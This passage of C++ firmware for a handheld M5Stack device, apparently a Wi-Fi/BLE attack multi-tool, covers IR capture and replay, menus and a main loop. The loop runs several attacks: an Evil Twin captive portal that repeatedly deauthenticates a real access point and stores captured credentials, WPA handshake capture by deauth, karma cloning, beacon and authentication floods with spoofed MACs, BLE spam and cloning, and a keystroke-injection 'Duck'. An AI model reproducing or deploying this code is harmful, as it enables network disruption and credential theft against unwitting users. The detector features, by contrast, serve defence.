    for (int h = 0; h < 2; h++) {
      if (ds[h] == 0) continue;
      bool isMark = (ls[h] == 0);
      if (n == 0 && !isMark) continue;              // skip leading idle space
      bool wantMark = (n % 2 == 0);
      if (isMark == wantMark) {
        if (n >= IR_MAX_DUR) return n;
        dur[n++] = ds[h];
      } else if (n > 0) {
        uint32_t merged = (uint32_t)dur[n - 1] + ds[h];
        dur[n - 1] = merged > 30000 ? 30000 : (uint16_t)merged;
      }
    }
  }
  if (n % 2 == 0 && n > 0) n--;                    // drop trailing space
  return n;
}

// Replay raw timings: mark = carrier on (level 1), space = off (level 0).
static bool irReplayDurations(const uint16_t *dur, int count) {
  if (count < 4 || appState == ST_IR_LEARN) return false;
  rmt_channel_handle_t tx = NULL;
  rmt_encoder_handle_t enc = NULL;
  rmt_tx_channel_config_t cfg = {};
  cfg.gpio_num = (gpio_num_t)IR_TX_PIN;
  cfg.clk_src = RMT_CLK_SRC_DEFAULT;
  cfg.resolution_hz = 1000000;                     // 1 us per tick
  cfg.mem_block_symbols = 128;
  cfg.trans_queue_depth = 4;
  if (rmt_new_tx_channel(&cfg, &tx) != ESP_OK) return false;
  rmt_carrier_config_t carrier = {};
  carrier.frequency_hz = IR_CARRIER_HZ;
  carrier.duty_cycle = 0.33f;
  bool ok = rmt_apply_carrier(tx, &carrier) == ESP_OK;
  rmt_copy_encoder_config_t encCfg = {};
  ok = ok && rmt_new_copy_encoder(&encCfg, &enc) == ESP_OK;
  ok = ok && rmt_enable(tx) == ESP_OK;
  if (ok) {
    static rmt_symbol_word_t sym[IR_MAX_DUR / 2];
    int nsym = 0;
    for (int i = 0; i < count; i += 2) {
      sym[nsym].duration0 = dur[i];
      sym[nsym].level0 = 1;
      sym[nsym].duration1 = (i + 1 < count) ? dur[i + 1] : 0;
      sym[nsym].level1 = 0;
      nsym++;
    }
    rmt_transmit_config_t txCfg = {};
    txCfg.loop_count = 0;
    ok = rmt_transmit(tx, enc, sym, nsym * sizeof(rmt_symbol_word_t), &txCfg) == ESP_OK;
    if (ok) ok = rmt_tx_wait_all_done(tx, 2000) == ESP_OK;
  }
  if (tx) { rmt_disable(tx); rmt_del_channel(tx); }
  if (enc) rmt_del_encoder(enc);
  return ok;
}

bool irReplaySlot(int slot) {
  static uint16_t dur[IR_MAX_DUR];
  String label; int count;
  if (!irLoadSlot(slot, label, dur, count)) return false;
  bool ok = irReplayDurations(dur, count);
  if (ok) logEvent(EV_IR_REPLAY, label);
  irLastMsg = ok ? ("Sent " + label) : "IR send failed";
  return ok;
}

String irExportJson() {
  String j = "{\"slots\":[";
  bool first = true;
  static uint16_t dur[IR_MAX_DUR];
  for (int i = 0; i < IR_SLOTS; i++) {
    String label; int count;
    if (!irLoadSlot(i, label, dur, count)) continue;
    if (!first) j += ",";
    first = false;
    j += "{\"slot\":" + String(i) + ",\"label\":" + jsonStr(label) +
         ",\"carrier_hz\":" + String(IR_CARRIER_HZ) + ",\"durations_us\":[";
    for (int k = 0; k < count; k++) { if (k) j += ","; j += String(dur[k]); }
    j += "]}";
  }
  j += "]}";
  return j;
}

static void irDrawScreen(const char* title, const String &l1, const String &l2, const String &l3) {
  fillBgBand(0, 135);
  uiHeaderBar(title, true);
  drawBatteryAt(206, 6, C_BONE_DIM, C_HDR_MID);
  uiCard(8, 36, 224, 72, false);
  M5.Lcd.setTextDatum(ML_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(C_BONE_HI, C_PANEL);
  M5.Lcd.drawString(l1, 18, 52);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_ASH, C_PANEL);
  M5.Lcd.drawString(l2, 18, 76);
  M5.Lcd.drawString(l3, 18, 92);
  drawBloodFrame();
}

static void irStopLearn(bool restoreSpeaker) {
  if (irRxChan) {
    rmt_disable(irRxChan);
    rmt_del_channel(irRxChan);
    irRxChan = NULL;
  }
  if (restoreSpeaker) { M5.Speaker.begin(); applyVolume(); }
}

static void irBackToMenu() {
  appState = ST_MENU_IR;
  menuSel = 0;
  drawMenu(true);
}

void startIrLearn() {
  ambientStop();
  M5.Speaker.end();   // amp noise breaks IR RX on the StickS3 (M5Stack docs)
  rmt_rx_channel_config_t cfg = {};
  cfg.gpio_num = (gpio_num_t)IR_RX_PIN;
  cfg.clk_src = RMT_CLK_SRC_DEFAULT;
  cfg.resolution_hz = 1000000;                     // 1 us per tick
  cfg.mem_block_symbols = 128;
  irRxDone = false; irRxNum = 0;
  bool ok = rmt_new_rx_channel(&cfg, &irRxChan) == ESP_OK;
  if (ok) {
    rmt_rx_event_callbacks_t cbs = {};
    cbs.on_recv_done = irRxCallback;
    ok = rmt_rx_register_event_callbacks(irRxChan, &cbs, NULL) == ESP_OK;
  }
  ok = ok && rmt_enable(irRxChan) == ESP_OK;
  if (ok) {
    rmt_receive_config_t rxCfg = {};
    rxCfg.signal_range_min_ns = 1000;
    rxCfg.signal_range_max_ns = 20000000;          // 20 ms gap ends a frame
    ok = rmt_receive(irRxChan, irRxSymbols, sizeof(irRxSymbols), &rxCfg) == ESP_OK;
  }
  if (!ok) {
    irStopLearn(true);
    toastMsg("IR RX failed");
    irBackToMenu();
    return;
  }
  appState = ST_IR_LEARN;
  irLearnDeadline = millis() + IR_LEARN_MS;
  irLearnDrawn = 0;
  irDrawScreen("IR LEARN", "Point remote here",
               "30cm+ away, press a button", "BtnA cancels - speaker off");
}

static void handleIrLearn() {
  webServer.handleClient();
  if (M5.BtnA.wasPressed()) {
    irStopLearn(true);
    irLastMsg = "Learn cancelled";
    irBackToMenu();
    return;
  }
  if (irRxDone) {
    irRxDone = false;
    static uint16_t dur[IR_MAX_DUR];
    int n = irFlatten(irRxSymbols, irRxNum, dur);
    if (irIsNecRepeat(dur, n) || n < 4) {
      // Repeat/idle frame: keep listening for the real one.
      rmt_receive_config_t rxCfg = {};
      rxCfg.signal_range_min_ns = 1000;
      rxCfg.signal_range_max_ns = 20000000;
      rmt_receive(irRxChan, irRxSymbols, sizeof(irRxSymbols), &rxCfg);
      return;
    }
    String label = irDescribe(dur, n);
    int slot = 0;
    while (slot < IR_SLOTS && LittleFS.exists(irSlotPath(slot))) slot++;
    if (slot >= IR_SLOTS) slot = 0;                // library full: reuse slot 1
    bool saved = irSaveSlot(slot, label, dur, n);
    irStopLearn(true);
    irLastMsg = saved ? ("Saved slot " + String(slot + 1) + ": " + label)
                      : "Save failed";
    if (saved) logEvent(EV_IR_LEARN, label);
    if (saved && soundOn) sfxSelect();
    toastMsg(saved ? "Soul captured!" : "Save failed");
    irBackToMenu();
    return;
  }
  long left = (long)irLearnDeadline - (long)millis();
  if (left <= 0) {
    irStopLearn(true);
    irLastMsg = "Nothing heard";
    toastMsg("Nothing heard");
    irBackToMenu();
    return;
  }
  if (millis() - irLearnDrawn > 500) {
    irLearnDrawn = millis();
    irDrawScreen("IR LEARN", "Listening...",
                 "30cm+ away, press a button",
                 String(left / 1000) + "s left - BtnA cancels");
  }
}

static void irDrawPick() {
  fillBgBand(0, 135);
  uiHeaderBar(irPickMode == 0 ? "IR REPLAY" : "IR DELETE", true);
  drawBatteryAt(206, 6, C_BONE_DIM, C_HDR_MID);
  int vis = irPickCount < 5 ? irPickCount : 5;
  int top = irPickSel >= vis ? irPickSel - vis + 1 : 0;
  for (int s = 0; s < vis; s++) {
    int i = top + s;
    int y = 32 + s * 18;
    bool sel = (i == irPickSel);
    uiCard(8, y, 224, 16, sel);
    M5.Lcd.setTextDatum(ML_DATUM);
    M5.Lcd.setTextSize(1);
    M5.Lcd.setTextColor(sel ? C_BONE_HI : C_BONE_DIM, sel ? C_SEL : C_PANEL);
    M5.Lcd.drawString(String(irPickSlots[i] + 1) + "  " + irSlotLabel(irPickSlots[i]), 18, y + 8);
  }
  M5.Lcd.setTextDatum(ML_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_ASH);
  M5.Lcd.drawString("B:move  holdB:back  A:ok", 10, 130);
  drawBloodFrame();
}

void startIrPick(int mode) {
  irPickMode = mode;
  irPickCount = 0;
  for (int i = 0; i < IR_SLOTS; i++)
    if (LittleFS.exists(irSlotPath(i))) irPickSlots[irPickCount++] = i;
  if (irPickCount == 0) {
    toastMsg("No IR saved");
    irBackToMenu();
    return;
  }
  irPickSel = 0;
  appState = ST_IR_PICK;
  irDrawPick();
}

static void handleIrPick() {
  webServer.handleClient();
  static bool backArmed = false;
  if (M5.BtnB.pressedFor(600)) {
    if (!backArmed) { backArmed = true; sfxBack(); irBackToMenu(); }
    return;
  }
  if (M5.BtnB.wasReleased()) {
    if (backArmed) { backArmed = false; return; }
    irPickSel = (irPickSel + 1) % irPickCount;
    sfxMove();
    irDrawPick();
  }
  if (M5.BtnA.wasPressed()) {
    int slot = irPickSlots[irPickSel];
    if (irPickMode == 0) {
      bool ok = irReplaySlot(slot);
      if (ok && soundOn) sfxSelect();
      toastMsg(ok ? "IR sent!" : "IR failed");
      irDrawPick();
    } else {
      irDeleteSlot(slot);
      toastMsg("Deleted");
      startIrPick(1);                              // refresh list (or back if empty)
    }
  }
}

void startIrMenu() {
  appState = ST_MENU_IR;
  menuSel = 0;
  drawMenu(true);
}

// Act on the highlighted item in the current menu.
void selectCurrent() {
  // "Back" rows groan descending; the sound toggle only confirms when it
  // ends up ON (turning sound off stays silent, as it should).
  bool isBack = (appState == ST_MENU_RECON  && menuSel == 24) ||
                (appState == ST_MENU_IR     && menuSel == 3)  ||
                (appState == ST_MENU_PORTAL && menuSel == 5)  ||
                (appState == ST_MENU_DUCK   && menuSel == 3)  ||
                (appState == ST_MENU_CONFIG && menuSel == 6);
  bool isSoundToggle = (appState == ST_MENU_CONFIG && menuSel == 0);
  if (isBack) sfxBack();
  else if (!isSoundToggle) sfxSelect();
  if (appState == ST_MENU_MAIN) {
    if (menuSel == 0)      { appState = ST_MENU_PORTAL; menuSel = 0; drawMenu(true); }
    else if (menuSel == 1) { appState = ST_MENU_DUCK;   menuSel = 0; drawMenu(true); }
    else if (menuSel == 2) { appState = ST_MENU_RECON;  menuSel = 0; drawMenu(true); }
    else if (menuSel == 3) { appState = ST_MENU_CONFIG; menuSel = 0; drawMenu(true); }
    else                   { doExit(); }
  } else if (appState == ST_MENU_RECON) {
    if (menuSel == 0)       { startProbeSniffer(); }
    else if (menuSel == 1)  { startBeaconFlood(); }
    else if (menuSel == 2)  { startKarma(); }
    else if (menuSel == 3)  { startBleScan(); }
    else if (menuSel == 4)  { startBleSpam(); }
    else if (menuSel == 5)  { startNetScan(); }
    else if (menuSel == 6)  { startBleClonePick(); }
    else if (menuSel == 7)  { startPktMon(); }
    else if (menuSel == 8)  { startDeauthDet(); }
    else if (menuSel == 9)  { startStaSniff(); }
    else if (menuSel == 10) { if (netDevCount > 0) startPortScan(0); }
    else if (menuSel == 11) { startSsdp(); }
    else if (menuSel == 12) { startDnsLog(); }
    else if (menuSel == 13) { startPwnaDet(); }
    else if (menuSel == 14) { startIrMenu(); }
    else if (menuSel == 15) { startAuthFlood(); }
    else if (menuSel == 16) { startDeauthStorm(); }
    else if (menuSel == 17) { startCsaAttack(); }
    else if (menuSel == 18) { startSsidFuzz(); }
    else if (menuSel == 19) { startEspnowFlood(); }
    else if (menuSel == 20) { startBleFlood(); }
    else if (menuSel == 21) { startSourApple(); }
    else if (menuSel == 22) { startBleDetect(); }
    else if (menuSel == 23) { startBleFuzz(); }
    else                    { appState = ST_MENU_MAIN; menuSel = 2; drawMenu(true); }
  } else if (appState == ST_MENU_IR) {
    if (menuSel == 0)      { startIrLearn(); }
    else if (menuSel == 1) { startIrPick(0); }
    else if (menuSel == 2) { startIrPick(1); }
    else                   { appState = ST_MENU_RECON; menuSel = 14; drawMenu(true); }
  } else if (appState == ST_MENU_PORTAL) {
    if (menuSel == 0)      { startPortal(); }               // -> ST_RUNNING (plain open AP)
    else if (menuSel == 1) { enterScan(SCAN_TWIN); }        // Evil Twin -> scan + pick target
    else if (menuSel == 2) { enterScan(SCAN_SNIFF); }       // Capture WPA -> scan + sniff handshake
    else if (menuSel == 3) { infoReturn = ST_MENU_PORTAL; infoReturnSel = 3; showDeviceInfo(); }
    else if (menuSel == 4) { resetCaptures(); }
    else                   { appState = ST_MENU_MAIN; menuSel = 0; drawMenu(true); }
  } else if (appState == ST_MENU_DUCK) {
    if (menuSel == 0)      { duckBle = false; startDuck(); }  // USB Duck -> ST_DUCK_RUNNING
    else if (menuSel == 1) { duckBle = true;  startDuck(); bleKbdBegin(); }  // BLE Duck
    else if (menuSel == 2) { infoReturn = ST_MENU_DUCK; infoReturnSel = 2; showDeviceInfo(); }
    else                   { appState = ST_MENU_MAIN; menuSel = 1; drawMenu(true); }
  } else {  // ST_MENU_CONFIG -- toggles repaint just their own row (snappy, no slide)
    if (menuSel == 0)      { soundOn = !soundOn; if (!soundOn) ambientStop(); saveSettings(); drawMenuRow(menuSel, true, 0); if (soundOn) sfxSelect(); }
    else if (menuSel == 1) { ambientOn = !ambientOn; if (!ambientOn) ambientStop(); saveSettings(); drawMenuRow(menuSel, true, 0); }
    else if (menuSel == 2) { ledBlinkOn = !ledBlinkOn; saveSettings(); drawMenuRow(menuSel, true, 0); }
    else if (menuSel == 3) { brightLevel = (brightLevel + 1) % 3; applyBrightness(); saveSettings(); drawMenuRow(menuSel, true, 0); }
    else if (menuSel == 4) { flipScreen(); }
    else if (menuSel == 5) { macRandomize = !macRandomize; saveSettings(); drawMenuRow(menuSel, true, 0); }
    else                   { appState = ST_MENU_MAIN; menuSel = 3; drawMenu(true); }
  }
}

// Tap BtnB to scroll the selection; hold BtnB to go back up one level (no need
// to scroll to "Back"); BtnA activates. A hold triggers the back action once and
// then swallows the release, so it never also advances the selection.
void handleMenuButtons() {
  if (appState == ST_MENU_SCAN) { handleScanButtons(); return; }  // Evil Twin target picker

  static bool backArmed = false;
  if (M5.BtnB.pressedFor(600)) {                 // hold = back to the parent menu
    if (!backArmed) {
      backArmed = true;
      sfxBack();
      if      (appState == ST_MENU_PORTAL) { appState = ST_MENU_MAIN; menuSel = 0; drawMenu(true); }
      else if (appState == ST_MENU_DUCK)   { appState = ST_MENU_MAIN; menuSel = 1; drawMenu(true); }
      else if (appState == ST_MENU_RECON)  { appState = ST_MENU_MAIN; menuSel = 2; drawMenu(true); }
      else if (appState == ST_MENU_IR)     { appState = ST_MENU_RECON; menuSel = 14; drawMenu(true); }
      else if (appState == ST_MENU_CONFIG) { appState = ST_MENU_MAIN; menuSel = 3; drawMenu(true); }
    }
    return;                                      // main menu has no parent
  }
  if (M5.BtnB.wasReleased()) {                   // tap = scroll the selection
    if (backArmed) { backArmed = false; return; }   // this release ends a hold-back
    int oldSel = menuSel;
    menuSel = (menuSel + 1) % currentMenuCount();
    moveSelection(oldSel);
  }
  if (M5.BtnA.wasPressed()) {
    selectCurrent();
  }
}

void setup() {
  auto cfg = M5.config();
  M5.begin(cfg);      // M5Unified: auto-detects the StickS3, brings up Display/Power/Speaker
  M5.Speaker.begin();            // enable the speaker amp (via the M5PM1 PMU)

#if DUCK_HID
  // Enumerate as a composite USB keyboard (+ CDC serial) for the WiFi Duck.
  // The host only gets "typed" at once a payload is triggered from the panel.
  DuckKbd.begin();
  USB.begin();
#endif

  loadSettings();     // restore persisted config (SSID, login, toggles, lifetime)
  skullLifeBeginSession();  // a new session in the skull's life (persisted)
  lifetimeLast = capcount;        // sync batch counter so we don't write immediately
  lifetimeTimer = millis();
  if (!LittleFS.begin(true)) {   // true = format on first boot / mount failure
    // FS unavailable: keep running RAM-only (captures just won't persist).
  }
  loadCapturesFromFlash();  // restore collected credentials saved before power-off

  // Seed a harmless example payload on first boot so the Duck panel isn't empty.
  if (!LittleFS.exists(DUCK_DEFAULT)) {
    duckWriteFile(DUCK_DEFAULT,
      "REM Example payload - opens Run and types a line (Windows)\n"
      "DELAY 600\n"
      "GUI r\n"
      "DELAY 400\n"
      "STRING notepad\n"
      "ENTER\n"
      "DELAY 900\n"
      "STRING Hello from VEXZORD - WiFi Duck!\n");
  }
  M5.Display.setRotation(screenRot);
  ledInit();          // no-op unless LED_PIN is set to a real GPIO
  applyBrightness();
  applyVolume();      // restore the saved speaker volume
  buildLaugh();       // pre-synthesize the laugh so the boot + first capture are instant

  bootScreen();       // animated splash
  registerRoutes();   // attach HTTP handlers once (AP starts later, from the menu)

  appState = ST_MENU_MAIN;
  menuSel = 0;
  drawMenu(true);     // boot into the menu (with entrance animation)
  logEvent(EV_BOOT, "VEXZORD awake");  // timeline starts with this boot
}

void loop() {
  M5.update();  // refresh button states every tick
  skullLifeTick();  // 1 Hz life bookkeeping (epochs, hunting/bored, best)
  ambientTick();    // macabre background loop (non-blocking, own channel)

  if (appState == ST_RUNNING) {
    // Hold the side button (BtnB) to stop the portal and return to the menu.
    if (M5.BtnB.pressedFor(800)) {
      stopPortal();
      appState = ST_MENU_MAIN;
      menuSel = 0;
      drawMenu(true);
      return;
    }

    // BtnA (front button) opens the loot QR, then cycles its pages, then closes.
    if (M5.BtnA.wasPressed()) {
      if (!showQR) { showQR = true; qrPage = 0; drawQRScreen(qrPage); }
      else if (qrPage + 1 < QR_PAGES) { qrPage++; drawQRScreen(qrPage); }
      else { showQR = false; previous = -1; drawMainScreen(); }   // back to dashboard
    }

    // Evil Twin: keep hammering the real AP so its clients roam to our clone.
    if (twinActive && (millis() - lastDeauth) >= 80) {
      lastDeauth = millis();
      sendDeauthBurst();
    }

    // Mascot animation runs faster than the 1 s dashboard tick so the jaw
    // can follow the laugh and the gaze glides instead of stepping.
    static unsigned long lastMascotAnim = 0;
    unsigned long animEvery = (laughStartMs &&
        millis() - laughStartMs < (unsigned long)LAUGH_TOTAL_MS) ? 55 : 200;
    if (!showQR && millis() - lastMascotAnim >= animEvery) {
      lastMascotAnim = millis();
      drawMascot();
    }

    if (!showQR && (millis() - lastTick) > TICK_TIMER) {   // QR screen stays put
      lastTick = millis();
      // Timeline: a fresh client on the AP is an observed moment worth keeping.
      static int prevClients = 0;
      int nowClients = WiFi.softAPgetStationNum();
      if (nowClients > prevClients)
        logEvent(EV_CLIENT, String(nowClients) + " client(s) on AP");
      prevClients = nowClients;
      if (capcount != previous) {
        previous = capcount;
        mascotEvent(MOOD_HAPPY, 4000);   // the mascot cackles over the fresh victim
        bloodSplat();       // horror splatter flash on a fresh capture
        drawMainScreen();   // full repaint with the new count
        dotOn = true;
      } else {
        dotOn = !dotOn;     // idle heartbeat: blink the "active" dot
        drawStatusDot(dotOn);
        drawBattery();      // keep the battery reading current
      }
    }
    updateBlink();
    staCheck();
    saveLifetime();
    dnsServer.processNextRequest();   // keep serving so the scanned link loads
    webServer.handleClient();
    return;
  }

  if (appState == ST_DUCK_RUNNING) {
    // Hold BtnB to stop the Duck (abort any running script) and return to menu.
    if (M5.BtnB.pressedFor(800)) {
      stopDuck();
      appState = ST_MENU_MAIN;
      menuSel = 1;
      drawMenu(true);
      return;
    }
    // BtnB tap (short press) cycles the armed payload slot (Bash Bunny-style).
    // A long hold still stops the Duck (handled above, before release).
    if (M5.BtnB.wasPressed() && duckSlotCount > 0) {
      duckArmedSlot = (duckArmedSlot + 1) % duckSlotCount;
      drawDuckScreenStatus();
    }
    // BtnA: physical trigger -- fire the currently armed payload.
    if (M5.BtnA.wasPressed() && !duckBusy) {
      String name = (duckSlotCount > 0) ? duckSlotName[duckArmedSlot] : String("payload");
      String s = duckReadFile(duckPathFor(name));
      if (s.length()) { duckStartScript(s); drawDuckScreenStatus(); }
    }

    duckTick();                        // advance the DuckyScript (non-blocking)
    dnsServer.processNextRequest();
    webServer.handleClient();

    if ((millis() - lastTick) > TICK_TIMER) {   // refresh status + battery ~1/s
      lastTick = millis();
      drawDuckScreenStatus();
    }
    return;
  }

  if (appState == ST_SNIFF) {
    // Hold BtnB to stop capturing and return to the Evil Portal menu.
    if (M5.BtnB.pressedFor(800)) {
      stopSniff();
      appState = ST_MENU_PORTAL;
      menuSel = 2;
      drawMenu(true);
      return;
    }
    // Keep deauthing the target so its clients reconnect (yielding a handshake).
    if ((millis() - lastDeauth) >= 150) {
      lastDeauth = millis();
      sendDeauthBurstIf(WIFI_IF_STA, twinBSSID);
    }
    sniffDrain();                        // write any queued frames to the pcap
    if ((millis() - lastTick) > 500) {   // refresh counters ~2/s
      lastTick = millis();
      drawSniffStatus();
    }
    return;
  }

  if (appState == ST_PROBE || appState == ST_KARMA) {
    bool karma = (appState == ST_KARMA);
    if (M5.BtnB.pressedFor(800)) {
      stopProbeRecon();
      appState = ST_MENU_RECON; menuSel = karma ? 2 : 0; drawMenu(true);
      return;
    }
    if (karma && M5.BtnA.wasPressed()) {       // clone the most-wanted SSID
      int t = probeTopIdx();
      if (t >= 0) { karmaClone(probeSsid[t]); return; }   // -> ST_RUNNING
    }
    if ((millis() - lastHop) > 280) {          // hop channels to catch more probes
      lastHop = millis();
      reconChannel = (reconChannel % 13) + 1;
      esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
    }
    bool changed = probeDrain();
    if (changed || (millis() - lastTick) > 1000) {
      lastTick = millis();
      drawProbeScreen(karma);
    }
    return;
  }

  if (appState == ST_BEACON) {
    if (M5.BtnB.pressedFor(800)) {
      stopBeaconFlood();
      appState = ST_MENU_RECON; menuSel = 1; drawMenu(true);
      return;
    }
    if ((millis() - lastBeacon) >= 100) {      // pace the flood (~10 passes/s)
      lastBeacon = millis();
      for (int i = 0; i < BEACON_N; i++) {
        uint8_t bssid[6] = { 0x02, (uint8_t)random(256), (uint8_t)random(256),
                             (uint8_t)random(256), (uint8_t)random(256), (uint8_t)i };
        int ln = buildBeacon(BEACON_LIST[i], reconChannel, bssid);
        esp_wifi_80211_tx(WIFI_IF_AP, beaconBuf, ln, false);
        beaconSent++;
      }
    }
    if ((millis() - lastHop) > 200) {          // rotate channel
      lastHop = millis();
      reconChannel = (reconChannel % 11) + 1;
      esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
    }
    if ((millis() - lastTick) > 400) {
      lastTick = millis();
      drawBeaconScreen();
    }
    return;
  }

  if (appState == ST_BLE_SCAN) {
    if (M5.BtnA.wasPressed() || M5.BtnB.pressedFor(800)) {
      stopBleScan();
      appState = ST_MENU_RECON; menuSel = 3; drawMenu(true);
      return;
    }
    if ((millis() - bleLastRedraw) > 800) {
      bleLastRedraw = millis();
      drawBleScreen();
    }
    return;
  }

  if (appState == ST_BLE_SPAM) {
    bleSpamTick();
    if (M5.BtnA.wasPressed()) {
      spamMode = (BleSpamMode)((spamMode + 1) % SPAM_MODE_COUNT);
      drawSpamScreen();
    }
    if (M5.BtnB.pressedFor(800)) {
      stopBleSpam();
      appState = ST_MENU_RECON; menuSel = 4; drawMenu(true);
      return;
    }
    if ((millis() - lastTick) > 500) {
      lastTick = millis();
      drawSpamScreen();
    }
    return;
  }

  if (appState == ST_NET_SCAN) {
    if (M5.BtnB.pressedFor(800)) {
      appState = ST_MENU_RECON; menuSel = 5; drawMenu(true);
      return;
    }
    if (M5.BtnA.wasPressed() && netDevCount > 0) {
      startPortScan(netScanTop < netDevCount ? netScanTop : 0);
      return;
    }
    if (M5.BtnB.wasReleased() && netDevCount > 0) {
      netScanTop += 5;
      if (netScanTop >= netDevCount) netScanTop = 0;
      drawNetScanScreen();
    }
    return;
  }

  if (appState == ST_BLE_CLONE_PICK) {
    if (M5.BtnB.pressedFor(800)) {
      BLE.getScan().stop();
      BLE.end();
      appState = ST_MENU_RECON; menuSel = 6; drawMenu(true);
      return;
    }
    if (M5.BtnB.wasReleased() && bleCount > 0) {
      cloneSel = (cloneSel + 1) % bleCount;
      if (cloneSel < cloneTop) cloneTop = cloneSel;
      if (cloneSel >= cloneTop + 5) cloneTop = cloneSel - 4;
      drawClonePickScreen();
    }
    if (M5.BtnA.wasPressed() && bleCount > 0) {
      BLE.getScan().stop();
      cloneDump(cloneSel);
      if (cloneProfile.valid) {
        cloneStartAdv();
        appState = ST_BLE_CLONE_RUN;
        drawCloneRunScreen();
      } else {
        startBleClonePick();
      }
    }
    if ((millis() - lastTick) > 1000) {
      lastTick = millis();
      drawClonePickScreen();
    }
    return;
  }

  if (appState == ST_BLE_CLONE_RUN) {
    if (M5.BtnB.pressedFor(800)) {
      stopBleClone();
      appState = ST_MENU_RECON; menuSel = 6; drawMenu(true);
      return;
    }
    return;
  }

  if (appState == ST_PKT_MON) {
    if (M5.BtnB.pressedFor(800)) {
      stopPktMon();
      appState = ST_MENU_RECON; menuSel = 7; drawMenu(true);
      return;
    }
    if ((millis() - lastHop) > 200) {
      lastHop = millis();
      reconChannel = (reconChannel % 13) + 1;
      esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
    }
    if ((millis() - pktLastSample) > 250) {
      pktLastSample = millis();
      uint32_t c = pktCounter; pktCounter = 0;
      pktTotal += c;
      pktHist[pktHistIdx] = (c > 65535) ? 65535 : (uint16_t)c;
      pktHistIdx = (pktHistIdx + 1) % PKTMON_HIST;
    }
    if ((millis() - lastTick) > 300) {
      lastTick = millis();
      drawPktMonScreen();
    }
    return;
  }

  if (appState == ST_DEAUTH_DET) {
    if (M5.BtnB.pressedFor(800)) {
      stopDeauthDet();
      appState = ST_MENU_RECON; menuSel = 8; drawMenu(true);
      return;
    }
    if ((millis() - lastHop) > 350) {
      lastHop = millis();
      reconChannel = (reconChannel % 13) + 1;
      esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
    }
    if ((millis() - deauthLastSample) > 250) {
      deauthLastSample = millis();
      uint32_t c = deauthCounter; deauthCounter = 0;
      deauthTotal += c;
      deauthHist[deauthHistIdx] = (c > 65535) ? 65535 : (uint16_t)c;
      deauthHistIdx = (deauthHistIdx + 1) % DEAUTH_HIST;
      deauthAlert = (c > 0);
      if (deauthAlert && soundOn) M5.Speaker.tone(2000, 80);
    }
    if ((millis() - lastTick) > 300) {
      lastTick = millis();
      drawDeauthDetScreen();
    }
    return;
  }

  if (appState == ST_STATION_SNIFF) {
    if (M5.BtnB.pressedFor(800)) {
      stopStaSniff();
      appState = ST_MENU_RECON; menuSel = 9; drawMenu(true);
      return;
    }
    if (M5.BtnB.wasReleased() && staCount > 0) {
      staTop += 6;
      if (staTop >= staCount) staTop = 0;
      drawStaScreen();
    }
    if ((millis() - lastHop) > 280) {
      lastHop = millis();
      reconChannel = (reconChannel % 13) + 1;
      esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
    }
    bool changed = staDrain();
    if (changed || (millis() - lastTick) > 1000) {
      lastTick = millis();
      drawStaScreen();
    }
    return;
  }

  if (appState == ST_PORT_SCAN) {
    if (M5.BtnB.pressedFor(800)) {
      appState = ST_MENU_RECON; menuSel = 10; drawMenu(true);
      return;
    }
    if (M5.BtnA.wasPressed() && netDevCount > 1) {
      pscanTarget = (pscanTarget + 1) % netDevCount;
      drawPortScanScreen();
      pscanRun(pscanTarget);
      drawPortScanScreen();
    }
    if (M5.BtnB.wasReleased()) {
      pscanTop++;
      drawPortScanScreen();
    }
    return;
  }

  if (appState == ST_SSDP) {
    if (M5.BtnB.pressedFor(800)) {
      appState = ST_MENU_RECON; menuSel = 11; drawMenu(true);
      return;
    }
    if (M5.BtnB.wasReleased() && ssdpCount > 0) {
      ssdpTop += 5;
      if (ssdpTop >= ssdpCount) ssdpTop = 0;
      drawSsdpScreen();
    }
    return;
  }

  if (appState == ST_DNS_LOG) {
    dnsServer.processNextRequest();
    webServer.handleClient();
    if (M5.BtnB.pressedFor(800)) {
      stopDnsLog();
      appState = ST_MENU_RECON; menuSel = 12; drawMenu(true);
      return;
    }
    if (M5.BtnB.wasReleased() && dnsLogCount > 0) {
      dnsLogTop += 7;
      if (dnsLogTop >= dnsLogCount) dnsLogTop = 0;
      drawDnsLogScreen();
    }
    if ((millis() - lastTick) > 1000) {
      lastTick = millis();
      drawDnsLogScreen();
    }
    return;
  }

  if (appState == ST_PWNA_DET) {
    if (M5.BtnB.pressedFor(800)) {
      stopPwnaDet();
      appState = ST_MENU_RECON; menuSel = 13; drawMenu(true);
      return;
    }
    if ((millis() - lastHop) > 280) {
      lastHop = millis();
      reconChannel = (reconChannel % 13) + 1;
      esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
    }
    bool changed = pwnaDrain();
    if (pwnaNewHit && soundOn) { M5.Speaker.tone(3000, 200); pwnaNewHit = false; }
    if (changed || (millis() - lastTick) > 1000) {
      lastTick = millis();
      drawPwnaScreen();
    }
    return;
  }

  if (appState == ST_AUTH_FLOOD) {
    if (M5.BtnB.pressedFor(800)) {
      stopAuthFlood();
      appState = ST_MENU_RECON; menuSel = 15; drawMenu(true);
      return;
    }
    if (M5.BtnA.wasPressed() && scanCount > 1) {
      authFloodTarget = (authFloodTarget + 1) % scanCount;
      uint8_t ch = scanCh[authFloodTarget] ? scanCh[authFloodTarget] : 1;
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    }
    if ((millis() - lastAuthFlood) >= 50) {
      lastAuthFlood = millis();
      static uint16_t authSeq = 0;
      for (int i = 0; i < 20; i++) {
        authSeq++;
        memcpy(authFrame + 4,  scanBssid[authFloodTarget], 6);
        uint8_t fakeSta[6] = { 0xDE, (uint8_t)random(256), (uint8_t)random(256),
                               (uint8_t)random(256), (uint8_t)random(256), (uint8_t)i };
        memcpy(authFrame + 10, fakeSta, 6);
        memcpy(authFrame + 16, scanBssid[authFloodTarget], 6);
        authFrame[22] = (uint8_t)(authSeq << 4);
        authFrame[23] = (uint8_t)(authSeq >> 4);
        esp_wifi_80211_tx(WIFI_IF_AP, authFrame, sizeof(authFrame), false);
        authFloodSent++;
      }
    }
    if ((millis() - lastTick) > 400) {
      lastTick = millis();
      drawAuthFloodScreen();
